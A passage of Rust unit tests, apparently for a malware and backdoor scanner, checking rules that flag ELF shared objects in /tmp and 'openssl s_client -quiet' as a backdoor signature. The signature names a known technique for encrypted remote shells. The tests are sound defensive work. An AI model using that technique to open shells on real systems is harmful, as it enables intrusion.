            "{hits:?}"
        );
    }

    #[test]
    fn non_executable_elf_shared_in_temp_is_flagged() {
        // Minimal ELF header with e_type = ET_DYN (3).
        let elf = vec![
            0x7f, b'E', b'L', b'F', 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0,
        ];
        let hits = analyze("/tmp/libfoo.so", &elf, false);
        assert!(
            hits.iter().any(|h| h.rule == "elf-shared-in-temp"),
            "{hits:?}"
        );
    }

    #[test]
    fn openssl_sclient_with_shell_is_a_backdoor() {
        let mut hits = Vec::new();
        signatures::match_text("openssl s_client -quiet", false, &mut hits);
        assert!(
            hits.iter().any(|h| h.rule == "backdoor-openssl-sclient"),
            "{hits:?}"
        );
        let mut quiet = Vec::new();
        signatures::match_text("openssl s_client", false, &mut quiet);
        assert!(
            !quiet.iter().any(|h| h.rule == "backdoor-openssl-sclient"),
            "{quiet:?}"
        );
    }

    #[test]
    fn bun_runtime_jit_temps_are_recognized() {
        assert!(crate::threat::process::is_runtime_jit_temp(
            "/tmp/.bun-1000-1a2b3c4d.so"
        ));
        assert!(!crate::threat::process::is_runtime_jit_temp(
            "/tmp/malware.so"
        ));
    }
}
